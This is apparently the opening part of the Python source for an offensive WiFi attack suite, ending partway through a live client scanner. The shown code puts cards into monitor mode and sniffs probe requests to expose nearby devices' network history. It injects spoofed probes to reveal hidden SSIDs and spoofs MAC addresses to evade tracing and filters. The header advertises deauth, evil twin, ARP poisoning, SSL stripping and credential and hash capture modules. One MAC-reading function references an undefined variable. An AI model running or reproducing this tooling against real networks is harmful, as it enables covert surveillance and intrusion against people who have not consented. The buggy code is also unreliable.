#!/usr/bin/env python3
"""
wifi_suite.py — God Level WiFi Attack Suite  v3.0
══════════════════════════════════════════════════════════════════════════════
Core:  Scan · Probe Sniffer · Hidden SSID · Live Clients · Signal Tracker
       MAC Spoof · PMKID · Deauth · WEP · Handshake · Evil Twin · Crack
       IDS Evasion · Rogue RADIUS · Passive Fingerprint · EAPOL Replay
       GPS+Wardriving · Karma · WPA3 Downgrade · Beacon Engine
       Yersinia L2 · NetAttack IP/Net · Auto Recon + CVE

Modules (auto-loaded from ./modules/):
  mitm     — ARP Poison · SSL Strip · Credential Sniffer
  llmnr    — LLMNR/NBT-NS/mDNS Poisoner · NTLMv2 Hash Capture
  cracker  — Advanced CPU+GPU Cracking Pipeline (WPA2/PMKID/NTLMv2)
  traffic  — Passive Traffic Analysis · Session Map · Zero TX
  wps      — WPS Pixie Dust · PIN Brute Force · Default PINs

Usage: sudo python wifi_suite.py [interface]
"""

import os, sys, time, threading, subprocess, signal, re, json, random, socket, struct, hashlib, hmac, binascii
from datetime import datetime
from collections import defaultdict

# ── Module system ──────────────────────────────────────────────────────────────
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    import modules as _modules
    _loaded, _failed = _modules.load_all_modules(verbose=False)
except Exception as _e:
    _modules = None
    _loaded  = []
    _failed  = []

# ── Scapy ─────────────────────────────────────────────────────────────────────
try:
    from scapy.all import (
        sniff, sendp, wrpcap, rdpcap, RadioTap,
        Dot11, Dot11Beacon, Dot11Elt, Dot11ProbeResp, Dot11ProbeReq,
        Dot11AssoReq, Dot11ReassoReq, Dot11Auth, Dot11Deauth, EAPOL
    )
except ImportError:
    print("[!] scapy not installed.  pip install scapy")
    sys.exit(1)

try:
    from tabulate import tabulate
    HAS_TABULATE = True
except ImportError:
    HAS_TABULATE = False

# ── Config ────────────────────────────────────────────────────────────────────
IFACE_ORIGINAL   = None
IFACE_MON        = None
CHANNEL_LIST     = list(range(1, 14))
HOP_INTERVAL     = 0.5
DEFAULT_WORDLIST = "/home/franzkafka/wordlists/rockyou.txt"
CAPTURE_DIR      = "/tmp/wifi_captures"
EVIL_TWIN_DIR    = "/tmp/evil_twin"

# ── Shared scan state ─────────────────────────────────────────────────────────
lock          = threading.Lock()
networks      = {}                    # bssid → network dict
clients       = defaultdict(set)      # bssid → {client macs}
handshakes    = set()                 # bssids with confirmed capture
probe_db      = defaultdict(set)      # client_mac → {ssids it's probing for}
hidden_reveal = {}                    # bssid → revealed ssid
current_chan  = 1
stop_event    = threading.Event()

# ── Safe I/O ──────────────────────────────────────────────────────────────────

def safe_input(prompt=""):
    try:
        return input(prompt)
    except (EOFError, KeyboardInterrupt):
        return ""

def safe_int(prompt, default=0):
    try:
        v = safe_input(prompt).strip()
        return int(v) if v else default
    except ValueError:
        return default

def press_enter(msg="\n  Press Enter to continue..."):
    safe_input(msg)

def clear():
    os.system("clear")

# ── Shell ─────────────────────────────────────────────────────────────────────

def run(cmd, capture=True):
    return subprocess.run(
        cmd, shell=True,
        stdout=subprocess.PIPE if capture else None,
        stderr=subprocess.PIPE if capture else None,
        text=True
    )

def check_dep_optional(name):
    return bool(run(f"which {name}").stdout.strip())

def detect_wireless_iface():
    r = run("iw dev | awk '/Interface/{print $2}'")
    ifaces = [l.strip() for l in r.stdout.splitlines() if l.strip()]
    if not ifaces:
        print("[!] No wireless interface found.")
        sys.exit(1)
    return ifaces[0]

def check_root():
    if os.geteuid() != 0:
        print("[!] Run as root: sudo python wifi_suite.py")
        sys.exit(1)

def check_dep(name, hint):
    if not check_dep_optional(name):
        print(f"[!] {name} not found.  Install: {hint}")
        sys.exit(1)

def get_mon_iface():
    r = run("iw dev | awk '/Interface/{print $2}'")
    for i in r.stdout.splitlines():
        if "mon" in i.strip():
            return i.strip()
    return None

def start_monitor_mode(iface):
    print("[*] Killing interfering processes...")
    run("airmon-ng check kill", capture=False)
    time.sleep(1)
    print(f"[*] Starting monitor mode on {iface}...")
    run(f"airmon-ng start {iface}")
    mon = get_mon_iface()
    if not mon:
        for c in [f"{iface}mon", "mon0", "wlan0mon"]:
            if run(f"ip link show {c} 2>/dev/null").returncode == 0:
                mon = c; break
    if not mon:
        run(f"ip link set {iface} down")
        run(f"iw {iface} set type monitor")
        run(f"ip link set {iface} up")
        mon = iface
    print(f"[+] Monitor interface: {mon}")
    return mon

def stop_monitor_mode(iface):
    print("\n[*] Restoring managed mode...")
    run(f"airmon-ng stop {iface}", capture=False)
    run("systemctl start NetworkManager")
    print("[+] Done.")

def set_channel(iface, ch):
    run(f"iw dev {iface} set channel {ch}")

def ensure_dir(d):
    os.makedirs(d, exist_ok=True)

def cap_path(ssid, bssid):
    s = re.sub(r'[^a-zA-Z0-9_-]', '_', ssid)
    return f"{CAPTURE_DIR}/{s}_{bssid.replace(':','')}.cap"

def pmkid_path(ssid, bssid):
    s = re.sub(r'[^a-zA-Z0-9_-]', '_', ssid)
    return f"{CAPTURE_DIR}/{s}_{bssid.replace(':','')}.pmkid"

# ── Encryption parser ─────────────────────────────────────────────────────────

def get_encryption(pkt):
    crypto = set()
    if pkt.haslayer(Dot11Elt):
        elt = pkt[Dot11Elt]
        while isinstance(elt, Dot11Elt):
            if elt.ID == 48:   # RSN IE — parse AKM suites for WPA3 detection
                data = bytes(elt.info)
                crypto.add("WPA2")   # RSN IE present = at minimum WPA2
                try:
                    off = 2 + 4   # skip Version(2) + Group Cipher(4)
                    if off + 2 <= len(data):
                        pc_cnt = int.from_bytes(data[off:off+2], "little"); off += 2 + pc_cnt * 4
                    if off + 2 <= len(data):
                        akm_cnt = int.from_bytes(data[off:off+2], "little"); off += 2
                        for _ in range(akm_cnt):
                            if off + 4 > len(data): break
                            akm_type = data[off + 3]
                            if akm_type == 8:  crypto.add("WPA3")   # SAE
                            if akm_type == 18: crypto.add("OWE")    # Enhanced Open
                            off += 4
                except Exception:
                    pass
            elif elt.ID == 221 and elt.info[:4] == b'\x00P\xf2\x01':
                crypto.add("WPA")
            elt = elt.payload
    cap = pkt.sprintf("{Dot11Beacon:%Dot11Beacon.cap%}").replace(" ", "")
    if "privacy" in cap.lower() and not crypto:
        crypto.add("WEP")
    # Build display string — show WPA3 first if present
    order = ["WPA3", "OWE", "WPA2", "WPA", "WEP"]
    ordered = [c for c in order if c in crypto]
    return "/".join(ordered) if ordered else "OPEN"

def get_channel_from_pkt(pkt):
    elt = pkt[Dot11Elt] if pkt.haslayer(Dot11Elt) else None
    while isinstance(elt, Dot11Elt):
        if elt.ID == 3 and len(elt.info) == 1:
            return int(elt.info[0])
        elt = elt.payload
    return current_chan

# ── Main scan packet handler ──────────────────────────────────────────────────

def handle_pkt(pkt):
    # ── Beacon / Probe Response → network table ───────────────────────────────
    if pkt.haslayer(Dot11Beacon) or pkt.haslayer(Dot11ProbeResp):
        bssid = pkt[Dot11].addr3
        if not bssid:
            return
        try:
            ssid = pkt[Dot11Elt].info.decode("utf-8", errors="replace").strip()
        except Exception:
            ssid = ""
        sig  = getattr(pkt, "dBm_AntSignal", "N/A")
        enc  = get_encryption(pkt)
        chan = get_channel_from_pkt(pkt)
        now  = datetime.now().strftime("%H:%M:%S")
        with lock:
            if bssid not in networks:
                networks[bssid] = {
                    "ssid": ssid or "<hidden>", "bssid": bssid,
                    "signal": sig, "enc": enc, "channel": chan,
                    "beacons": 0, "first": now, "last": now,
                    "vendor": oui_lookup_local(bssid),
                    "gps_lat": None, "gps_lon": None, "gps_alt": None,
                }
            else:
                networks[bssid]["beacons"] += 1
                networks[bssid]["last"] = now
                if sig != "N/A":
                    networks[bssid]["signal"] = sig
                # Reveal hidden SSID when we see it in a probe response
                if ssid and networks[bssid]["ssid"] == "<hidden>":
                    networks[bssid]["ssid"] = ssid
                    hidden_reveal[bssid] = ssid
                # Auto-tag GPS if we have a fix and network not yet tagged
                if networks[bssid]["gps_lat"] is None and gps_has_fix():
                    fix = gps_get_fix()
                    networks[bssid]["gps_lat"] = fix["lat"]
                    networks[bssid]["gps_lon"] = fix["lon"]
                    networks[bssid]["gps_alt"] = fix.get("alt")

    # ── Probe Request → probe_db ──────────────────────────────────────────────
    elif pkt.haslayer(Dot11ProbeReq):
        src = pkt[Dot11].addr2
        if not src or src == "ff:ff:ff:ff:ff:ff":
            return
        try:
            ssid = pkt[Dot11Elt].info.decode("utf-8", errors="replace").strip()
        except Exception:
            ssid = ""
        if ssid:
            with lock:
                probe_db[src].add(ssid)

    # ── Association + data frames → client table ─────────────────────────────
    # Catch associations, reassociations, auth frames AND regular data frames
    # so the global clients dict is populated even when no fresh associations occur.
    if pkt.haslayer(Dot11):
        a1 = (pkt[Dot11].addr1 or "").lower()
        a2 = (pkt[Dot11].addr2 or "").lower()
        # Identify BSSID (addr3 is the AP in infrastructure mode)
        a3 = (pkt[Dot11].addr3 or "").lower()
        BROADCAST = "ff:ff:ff:ff:ff:ff"
        # Association / reassociation
        if pkt.haslayer(Dot11AssoReq) or pkt.haslayer(Dot11ReassoReq):
            ap, cli = a1, a2
            if ap and cli and cli != BROADCAST:
                with lock:
                    clients[ap].add(cli)
        # Data frames (type=2): addr1=receiver, addr2=transmitter, addr3=BSSID
        # or ToDS/FromDS variants — check both directions
        elif pkt.type == 2 and a3:
            with lock:
                if a3 in networks:
                    # a2 is the transmitting station (client→AP)
                    if a2 and a2 != BROADCAST and a2 != a3:
                        clients[a3].add(a2)
                    # a1 is the receiving station (AP→client)
                    if a1 and a1 != BROADCAST and a1 != a3:
                        clients[a3].add(a1)

# ── Scan display ──────────────────────────────────────────────────────────────

def render(iface):
    clear()
    with lock:
        ch_display = current_chan
    print("=" * 80)
    print(f"  WiFi Suite  |  {iface}  |  CH:{ch_display:>2}  |  {datetime.now().strftime('%H:%M:%S')}")
    print(f"  Ctrl+C → stop scanning and pick a target")
    print("=" * 80)
    with lock:
        nets = sorted(networks.values(),
                      key=lambda x: x["signal"] if isinstance(x["signal"], int) else -999,
                      reverse=True)
        probes = len(probe_db)
        revealed = len(hidden_reveal)
    if not nets:
        print("\n  Scanning... no networks yet.\n")
    else:
        rows = []
        for n in nets:
            hs     = "★" if n["bssid"] in handshakes else ""
            cl     = len(clients.get(n["bssid"], []))
            vendor = (n.get("vendor") or "")[:14]
            gps    = "✓" if n.get("gps_lat") is not None else ""
            rows.append([n["bssid"], n["ssid"][:22], n["signal"],
                         n["channel"], n["enc"], n["beacons"], cl, vendor, gps, hs])
        hdrs = ["BSSID", "SSID", "PWR", "CH", "ENC", "BCN", "CL", "VENDOR", "GPS", "HS"]
        if HAS_TABULATE:
            print(tabulate(rows, headers=hdrs, tablefmt="simple"))
        else:
            fmt = "{:<19} {:<23} {:>4} {:>4} {:>9} {:>6} {:>4}  {:<15} {} {}"
            print(fmt.format(*hdrs))
            print("-" * 92)
            for row in rows:
                print(fmt.format(*[str(x) for x in row]))
    print()
    print(f"  Networks:{len(nets)}  Clients:{sum(len(v) for v in clients.values())}  "
          f"Handshakes:{len(handshakes)}  Probing devices:{probes}  Hidden revealed:{revealed}")

def display_loop(iface):
    while not stop_event.is_set():
        render(iface)
        time.sleep(1)

# ── Channel hopper ────────────────────────────────────────────────────────────

def channel_hop(iface):
    global current_chan
    while not stop_event.is_set():
        for ch in CHANNEL_LIST:
            if stop_event.is_set():
                break
            with lock:
                current_chan = ch
            run(f"iw dev {iface} set channel {ch}")
            time.sleep(HOP_INTERVAL)

# ── Target selection ──────────────────────────────────────────────────────────

def select_target():
    with lock:
        nets = sorted(networks.values(),
                      key=lambda x: x["signal"] if isinstance(x["signal"], int) else -999,
                      reverse=True)
    if not nets:
        print("[!] No networks found.")
        return None
    clear()
    print("\n  SELECT TARGET\n")
    print(f"  {'#':<4} {'BSSID':<19} {'SSID':<28} {'PWR':>4} {'CH':>4} {'ENC':<10} {'CL':>3} {'HS'}")
    print("  " + "─" * 78)
    for i, n in enumerate(nets):
        cl = len(clients.get(n["bssid"], []))
        hs = "★" if n["bssid"] in handshakes else ""
        print(f"  {i:<4} {n['bssid']:<19} {n['ssid'][:27]:<28} "
              f"{str(n['signal']):>4} {n['channel']:>4} {n['enc']:<10} {cl:>3} {hs}")
    print()
    choice = safe_int("  Enter number (or -1 to cancel): ", default=-1)
    if choice < 0 or choice >= len(nets):
        return None
    return nets[choice]

# ══════════════════════════════════════════════════════════════════════════════
#  FEATURE: PROBE REQUEST SNIFFER
#  Passively sniff all probe requests on all channels.
#  Shows every nearby device and the SSIDs they're searching for —
#  revealing past network history of each device.
# ══════════════════════════════════════════════════════════════════════════════

def probe_sniffer(iface):
    local_db   = {}          # mac → {ssids, count, last, signal}
    db_lock    = threading.Lock()
    sniff_stop = threading.Event()

    def on_pkt(pkt):
        if not pkt.haslayer(Dot11ProbeReq):
            return
        src = (pkt[Dot11].addr2 or "").lower()
        if not src or src == "ff:ff:ff:ff:ff:ff":
            return
        try:
            ssid = pkt[Dot11Elt].info.decode("utf-8", errors="replace").strip()
        except Exception:
            ssid = ""
        sig = getattr(pkt, "dBm_AntSignal", None)
        now = datetime.now().strftime("%H:%M:%S")
        with db_lock:
            if src not in local_db:
                local_db[src] = {"ssids": set(), "count": 0, "last": now, "signal": sig}
            local_db[src]["count"] += 1
            local_db[src]["last"]   = now
            if sig is not None:
                local_db[src]["signal"] = sig
            if ssid:
                local_db[src]["ssids"].add(ssid)
                # also update global probe_db
                with lock:
                    probe_db[src].add(ssid)

    def display():
        while not sniff_stop.is_set():
            clear()
            print("=" * 78)
            print(f"  PROBE REQUEST SNIFFER  |  All channels  |  {datetime.now().strftime('%H:%M:%S')}")
            print(f"  Passively revealing device network history  |  Ctrl+C to stop")
            print("=" * 78)
            with db_lock:
                entries = sorted(local_db.items(),
                                 key=lambda x: x[1]["count"], reverse=True)
            if not entries:
                print("\n  Listening for probe requests...\n")
            else:
                print(f"\n  {'DEVICE MAC':<19} {'PWR':>4}  {'PROBES':>6}  {'LAST':>8}  NETWORKS SEARCHED")
                print("  " + "─" * 74)
                for mac, d in entries:
                    sig     = str(d["signal"]) if d["signal"] is not None else "N/A"
                    ssids   = ", ".join(sorted(d["ssids"])) or "(broadcast)"
                    ssid_s  = (ssids[:44] + "…") if len(ssids) > 45 else ssids
                    print(f"  {mac:<19} {sig:>4}  {d['count']:>6}  {d['last']:>8}  {ssid_s}")
            print(f"\n  Devices seen: {len(entries)}  "
                  f"Total probes: {sum(d['count'] for _, d in entries)}")
            time.sleep(1)

    clear()
    print("\n  [*] Probe sniffer starting — hopping all channels...\n")

    disp_th  = threading.Thread(target=display, daemon=True)
    disp_th.start()

    def _sniff():
        try:
            sniff(iface=iface, prn=on_pkt, store=False,
                  stop_filter=lambda _: sniff_stop.is_set())
        except Exception:
            pass

    sniff_th = threading.Thread(target=_sniff, daemon=True)
    sniff_th.start()

    try:
        while not sniff_stop.is_set():
            time.sleep(0.2)
    except KeyboardInterrupt:
        pass
    finally:
        sniff_stop.set()
        time.sleep(0.5)

    with db_lock:
        total_devices = len(local_db)
        total_nets    = sum(len(d["ssids"]) for d in local_db.values())

    clear()
    print(f"\n  [✓] Probe sniffer stopped.")
    print(f"  Captured: {total_devices} devices probing for {total_nets} unique networks\n")
    press_enter()

# ══════════════════════════════════════════════════════════════════════════════
#  FEATURE: HIDDEN SSID REVEALER
#  Display all hidden networks seen during scan and any that have been
#  auto-revealed by capturing a probe response or association frame.
#  Also actively sends probe requests to try to provoke a response.
# ══════════════════════════════════════════════════════════════════════════════

def hidden_ssid_revealer(iface):
    clear()
    print(f"\n  ╔══════════════════════════════════════════════╗")
    print(f"  ║        HIDDEN SSID REVEALER                  ║")
    print(f"  ╚══════════════════════════════════════════════╝\n")

    with lock:
        hidden = {b: n for b, n in networks.items() if n["ssid"] == "<hidden>"}
        already = dict(hidden_reveal)

    if already:
        print(f"  Already revealed during scan:\n")
        for bssid, ssid in already.items():
            print(f"    ★ {bssid}  →  {ssid}")
        print()

    if not hidden:
        print(f"  [✓] No more hidden networks to probe.")
        press_enter()
        return

    print(f"  Hidden networks still unresolved: {len(hidden)}\n")
    for b, n in hidden.items():
        print(f"    {b}  CH:{n['channel']}  {n['enc']}")

    print(f"\n  [*] Sending directed probe requests to trigger responses...")
    print(f"  [*] Listening 20 seconds per target  |  Ctrl+C to skip to results\n")

    reveal_lock = threading.Lock()
    new_reveals = {}
    sniff_stop  = threading.Event()

    def on_pkt(pkt):
        if not (pkt.haslayer(Dot11Beacon) or pkt.haslayer(Dot11ProbeResp)):
            return
        bssid = pkt[Dot11].addr3
        if not bssid or bssid not in hidden:
            return
        try:
            ssid = pkt[Dot11Elt].info.decode("utf-8", errors="replace").strip()
        except Exception:
            ssid = ""
        if ssid:
            with reveal_lock:
                new_reveals[bssid] = ssid
            with lock:
                if bssid in networks:
                    networks[bssid]["ssid"] = ssid
                hidden_reveal[bssid] = ssid
            print(f"\r  [★] REVEALED: {bssid}  →  {ssid}                    ")

    sniff_th = threading.Thread(
        target=lambda: sniff(iface=iface, prn=on_pkt, store=False,
                             stop_filter=lambda _: sniff_stop.is_set()),
        daemon=True
    )
    sniff_th.start()

    try:
        for bssid, net in hidden.items():
            ch = net["channel"]
            print(f"  [>] Probing {bssid} on CH{ch}...", end="", flush=True)
            set_channel(iface, ch)
            time.sleep(0.3)
            # Send wildcard + directed probe requests
            fake_mac = "02:" + ":".join(f"{random.randint(0,255):02x}" for _ in range(5))
            for _ in range(10):
                # Directed (empty SSID to elicit response)
                pkt_probe = (RadioTap() /
                             Dot11(type=0, subtype=4, addr1=bssid,
                                   addr2=fake_mac, addr3=bssid) /
                             Dot11Elt(ID=0, info=b"") /
                             Dot11Elt(ID=1, info=b'\x82\x84\x8b\x96'))
                sendp(pkt_probe, iface=iface, verbose=False)
                time.sleep(0.3)
            with reveal_lock:
                if bssid in new_reveals:
                    print(f"  ← {new_reveals[bssid]}")
                else:
                    print()
    except KeyboardInterrupt:
        pass
    finally:
        sniff_stop.set()
        time.sleep(0.3)

    print(f"\n  ─────────────────────────────────────────────────")
    print(f"  RESULTS\n")
    with reveal_lock:
        total = {**already, **new_reveals}
    if total:
        for bssid, ssid in total.items():
            tag = " ← NEW" if bssid in new_reveals else " (from scan)"
            print(f"    ★ {bssid}  →  {ssid}{tag}")
    else:
        print(f"    [✗] No hidden SSIDs revealed.")
        print(f"    Tips: hidden APs only respond when a known client probes.")
        print(f"          Try again when a real client is nearby.")
    print()
    press_enter()

# ══════════════════════════════════════════════════════════════════════════════
#  FEATURE: SIGNAL STRENGTH TRACKER
#  Lock to target, track signal dBm over time, draw live ASCII bar chart.
#  Useful for physically locating an AP or testing antenna placement.
# ══════════════════════════════════════════════════════════════════════════════

def signal_tracker(iface, target):
    bssid    = target["bssid"]
    ssid     = target["ssid"]
    channel  = target["channel"]
    history  = []          # list of (timestamp_str, dBm)
    hist_lock = threading.Lock()
    stop_sig  = threading.Event()
    MAX_HIST  = 40         # bars shown on screen

    def on_pkt(pkt):
        if not pkt.haslayer(Dot11):
            return
        a3  = (pkt[Dot11].addr3 or "").lower()
        a2  = (pkt[Dot11].addr2 or "").lower()
        bl  = bssid.lower()
        if bl not in (a2, a3):
            return
        if not (pkt.haslayer(Dot11Beacon) or pkt.haslayer(Dot11ProbeResp)):
            return
        sig = getattr(pkt, "dBm_AntSignal", None)
        if sig is None:
            return
        ts = datetime.now().strftime("%H:%M:%S")
        with hist_lock:
            history.append((ts, sig))
            if len(history) > 200:
                history.pop(0)

    def sig_bar(dbm):
        # Map dBm (-90 worst → -20 best) to bar length 0–38
        clamped = max(-90, min(-20, dbm))
        length  = int((clamped + 90) / 70 * 38)
        if dbm >= -50:
            bar = "█" * length
            col = "EXCELLENT"
        elif dbm >= -65:
            bar = "▓" * length
            col = "GOOD     "
        elif dbm >= -75:
            bar = "▒" * length
            col = "FAIR     "
        else:
            bar = "░" * length
            col = "WEAK     "
        return bar, col

    def display():
        while not stop_sig.is_set():
            with hist_lock:
                recent   = list(history[-MAX_HIST:])
                all_sigs = [s for _, s in history]
            clear()
            print("=" * 62)
            print(f"  SIGNAL TRACKER  |  {ssid}  ({bssid})")
            print(f"  Channel: {channel}  |  Ctrl+C to stop")
            print("=" * 62)
            if not recent:
                print("\n  Waiting for beacons...\n")
            else:
                cur_sig          = recent[-1][1]
                bar, quality     = sig_bar(cur_sig)
                avg_sig          = int(sum(all_sigs) / len(all_sigs))
                peak_sig         = max(all_sigs)
                worst_sig        = min(all_sigs)
                print(f"\n  Current : {cur_sig:>4} dBm  [{bar:<38}]  {quality}")
                print(f"  Average : {avg_sig:>4} dBm    Peak: {peak_sig} dBm    Worst: {worst_sig} dBm")
                print(f"  Samples : {len(all_sigs)}\n")
                print(f"  HISTORY (newest right):")
                print(f"  {'─' * 44}")
                # Mini sparkline
                spark_data = [s for _, s in recent]
                spark_line = ""
                for s in spark_data:
                    clamped = max(-90, min(-20, s))
                    idx = int((clamped + 90) / 70 * 7)
                    spark_line += " ▁▂▃▄▅▆▇█"[idx]
                print(f"  {spark_line}")
                print(f"  -90dBm {'─' * 36} -20dBm")
                print(f"\n  Last 5 readings:")
                for ts, s in recent[-5:]:
                    b, q = sig_bar(s)
                    print(f"    {ts}  {s:>4} dBm  [{b[:20]:<20}]  {q}")
            time.sleep(0.5)

    print(f"\n  [*] Locking to channel {channel}...")
    set_channel(iface, channel)
    time.sleep(0.3)

    disp_th = threading.Thread(target=display, daemon=True)
    disp_th.start()

    def _sniff():
        try:
            sniff(iface=iface, prn=on_pkt, store=False,
                  stop_filter=lambda _: stop_sig.is_set())
        except Exception:
            pass

    sniff_th = threading.Thread(target=_sniff, daemon=True)
    sniff_th.start()

    try:
        while not stop_sig.is_set():
            time.sleep(0.2)
    except KeyboardInterrupt:
        pass
    finally:
        stop_sig.set()
        time.sleep(0.3)

    with hist_lock:
        all_sigs = [s for _, s in history]

    clear()
    if all_sigs:
        print(f"\n  [✓] Signal tracking complete.")
        print(f"  Samples : {len(all_sigs)}")
        print(f"  Average : {int(sum(all_sigs)/len(all_sigs))} dBm")
        print(f"  Peak    : {max(all_sigs)} dBm")
        print(f"  Worst   : {min(all_sigs)} dBm\n")
    press_enter()

# ══════════════════════════════════════════════════════════════════════════════
#  FEATURE: MAC SPOOFER
#  Randomise or set a custom MAC on the monitor interface before attacking.
#  Harder to trace, harder to detect, bypasses MAC-based filters.
# ══════════════════════════════════════════════════════════════════════════════

def read_mac(iface):
    """
    Read MAC address for any interface type including monitor mode.
    Tries sysfs first (always works), then iw dev, then ip link.
    """
    # sysfs — works for every interface type including monitor
    try:
        with open(f"/sys/class/net/{iface}/address") as f:
            mac = f.read().strip().lower()
        if re.match(r'^[0-9a-f]{2}(:[0-9a-f]{2}){5}$', mac):
            return mac
    except Exception:
        pass
    # iw dev info
    out = run(f"iw dev {iface} info 2>/dev/null").stdout
    m = re.search(r'addr\s+([0-9a-f]{2}(?::[0-9a-f]{2}){5})', out)
    if m:
        return m.group(1)
    # ip link
    out2 = run(f"ip link show {iface} 2>/dev/null").stdout
    r = run(f"ip link show {iface} 2>/dev/null | grep ether | awk '{{print $2}}'")  # noqa
    if m2:
        return m2.group(1)
    return None


def get_base_iface(mon_iface):
    """
    Given a monitor interface name like wlp4s0mon or wlan0mon,
    return the underlying physical interface name.
    Checks by stripping 'mon' suffix and verifying the iface exists.
    """
    # Try stripping 'mon' suffix
    for suffix in ['mon', '']:
        candidate = re.sub(r'mon$', '', mon_iface) if suffix == 'mon' else mon_iface
        if candidate and candidate != mon_iface:
            if os.path.exists(f"/sys/class/net/{candidate}"):
                return candidate
    # Fall back to IFACE_ORIGINAL global
    if IFACE_ORIGINAL:
        return IFACE_ORIGINAL
    return None


def mac_spoofer(iface):
    """
    Spoof MAC on a monitor interface.

    Key insight: you CANNOT change the MAC of an active monitor interface
    directly — the driver ignores it or errors out.  The correct method is:
      1. Stop monitor mode (airmon-ng stop)
      2. Change MAC on the BASE physical interface
      3. Restart monitor mode (airmon-ng start)

    This function handles all of that transparently.
    """
    clear()
    print(f"\n  ╔══════════════════════════════════════════════╗")
    print(f"  ║           MAC ADDRESS SPOOFER                ║")
    print(f"  ╚══════════════════════════════════════════════╝\n")

    # Detect base physical interface
    base_iface = get_base_iface(iface)
    if not base_iface:
        base_iface = iface   # fallback

    # Read current MAC — try monitor iface first, then base iface
    current_mac = read_mac(iface) or read_mac(base_iface) or "unknown"

    # Also try permanent hardware MAC for display
    perm_mac = run(f"ethtool -P {base_iface} 2>/dev/null").stdout
    m_perm   = re.search(r'([0-9a-f]{2}(?::[0-9a-f]{2}){5})', perm_mac, re.I)
    hw_mac   = m_perm.group(1).lower() if m_perm else current_mac

    print(f"  Monitor iface : {iface}")
    print(f"  Base iface    : {base_iface}")
    print(f"  Current MAC   : {current_mac}")
    print(f"  Hardware MAC  : {hw_mac}\n")
    print(f"  [*] Note: MAC is changed on the BASE interface.")
    print(f"  [*] Monitor mode will be briefly restarted.\n")
    print(f"  [1] Random MAC       (fully random, locally administered bit set)")
    print(f"  [2] Random vendor    (randomise last 3 octets, keep hardware OUI)")
    print(f"  [3] Custom MAC       (enter your own)")
    print(f"  [4] Restore original (hardware MAC)")
    print(f"  [0] Cancel\n")

    choice = safe_input("  Choose: ").strip()
    if choice == "0" or not choice:
        return

    new_mac = None

    if choice == "1":
        octets    = [random.randint(0, 255) for _ in range(6)]
        octets[0] = (octets[0] & 0xFE) | 0x02   # locally administered, unicast
        new_mac   = ":".join(f"{o:02x}" for o in octets)

    elif choice == "2":
        oui_src = hw_mac if hw_mac != "unknown" else current_mac
        if oui_src == "unknown" or len(oui_src.split(":")) < 3:
            print(f"  [!] Cannot read OUI from hardware MAC.")
            print(f"  [!] Use option [1] (fully random) instead.")
            press_enter()
            return
        oui     = ":".join(oui_src.split(":")[:3])
        last3   = ":".join(f"{random.randint(0,255):02x}" for _ in range(3))
        new_mac = f"{oui}:{last3}"
        print(f"  [*] Using OUI: {oui}")

    elif choice == "3":
        raw = safe_input("  Enter MAC (e.g. aa:bb:cc:dd:ee:ff): ").strip().lower()
        # Accept dashes or colons
        raw = raw.replace("-", ":").replace(".", ":")
        if not re.match(r'^[0-9a-f]{2}(:[0-9a-f]{2}){5}$', raw):
            print(f"  [!] Invalid MAC format.")
            print(f"  [!] Expected: aa:bb:cc:dd:ee:ff  (hex digits, colon-separated)")
            press_enter()
            return
        new_mac = raw

    elif choice == "4":
        new_mac = hw_mac
        if new_mac == "unknown":
            print(f"  [!] Hardware MAC unknown — cannot restore.")
            print(f"  [!] Install ethtool: sudo pacman -S ethtool")
            press_enter()
            return
        print(f"  [*] Will restore to hardware MAC: {new_mac}")

    if not new_mac:
        return

    print(f"\n  [*] Stopping monitor mode on {iface}...")
    run(f"airmon-ng stop {iface}")
    time.sleep(1)

    # Bring base interface down, change MAC, bring back up
    print(f"  [*] Changing MAC on {base_iface} to {new_mac}...")
    run(f"ip link set {base_iface} down")
    time.sleep(0.3)

    if check_dep_optional("macchanger"):
        r = run(f"macchanger -m {new_mac} {base_iface}")
        if r.returncode != 0:
            # macchanger failed, try ip link directly
            run(f"ip link set {base_iface} address {new_mac}")
    else:
        run(f"ip link set {base_iface} address {new_mac}")

    time.sleep(0.3)

    # Verify on base iface BEFORE restarting monitor
    applied = read_mac(base_iface) or "unknown"
    success = applied.lower() == new_mac.lower()

    print(f"  [*] Restarting monitor mode on {base_iface}...")
    run(f"airmon-ng start {base_iface}")
    time.sleep(2)

    # Find the new monitor interface name (may have changed)
    new_mon = get_mon_iface() or iface
    # Update global so rest of session uses correct interface
    global IFACE_MON
    IFACE_MON = new_mon

    print()
    if success:
        print(f"  ╔══════════════════════════════════════════════╗")
        print(f"  ║  [✓] MAC SPOOF SUCCESSFUL                    ║")
        print(f"  ╚══════════════════════════════════════════════╝")
        print(f"\n  Before  : {current_mac}")
        print(f"  After   : {applied}")
        print(f"  Monitor : {new_mon}\n")
    else:
        print(f"  [!] MAC change result unclear.")
        print(f"  [*] Expected  : {new_mac}")
        print(f"  [*] Detected  : {applied}")
        print(f"  [*] Monitor   : {new_mon}")
        print(f"  [*] If driver cached the HW MAC, traffic may still use: {new_mac}")
        print(f"  [*] Tip: some drivers (Intel iwlwifi) require a reboot to spoof.\n")

    press_enter()

# ══════════════════════════════════════════════════════════════════════════════
#  LIVE CLIENT SCANNER
# ══════════════════════════════════════════════════════════════════════════════

def live_client_scanner(iface, target):
    bssid       = target["bssid"]
    ssid        = target["ssid"]
    channel     = target["channel"]
    client_data = {}
    client_lock = threading.Lock()
    scan_stop   = threading.Event()

    def on_pkt(pkt):
        if not pkt.haslayer(Dot11):
            return
        a1  = (pkt[Dot11].addr1 or "").lower()
        a2  = (pkt[Dot11].addr2 or "").lower()
        bl  = bssid.lower()
        sig = getattr(pkt, "dBm_AntSignal", None)
        now = datetime.now().strftime("%H:%M:%S")
        client_mac = None
        if a1 == bl and a2 and a2 != "ff:ff:ff:ff:ff:ff":
            client_mac = a2
        elif a2 == bl and a1 and a1 != "ff:ff:ff:ff:ff:ff":
            client_mac = a1
        if not client_mac:
            return
        dev_type = "unknown"
        if pkt.haslayer(Dot11AssoReq) or pkt.haslayer(Dot11ReassoReq):
            dev_type = "station"
        elif pkt.haslayer(EAPOL):
            dev_type = "authenticating"
        elif pkt.type == 2:
            dev_type = "active"
        elif pkt.type == 0:
            dev_type = "probing"
        with client_lock:
            if client_mac not in client_data:
                client_data[client_mac] = {"signal": sig, "last": now,
                                           "pkts": 1, "type": dev_type, "first": now}
            else:
                c = client_data[client_mac]
                c["pkts"] += 1
                c["last"]  = now
                if sig is not None:
                    c["signal"] = sig
                if dev_type != "unknown":
                    c["type"] = dev_type

    def display_clients():
        while not scan_stop.is_set():
            clear()
            print("=" * 70)
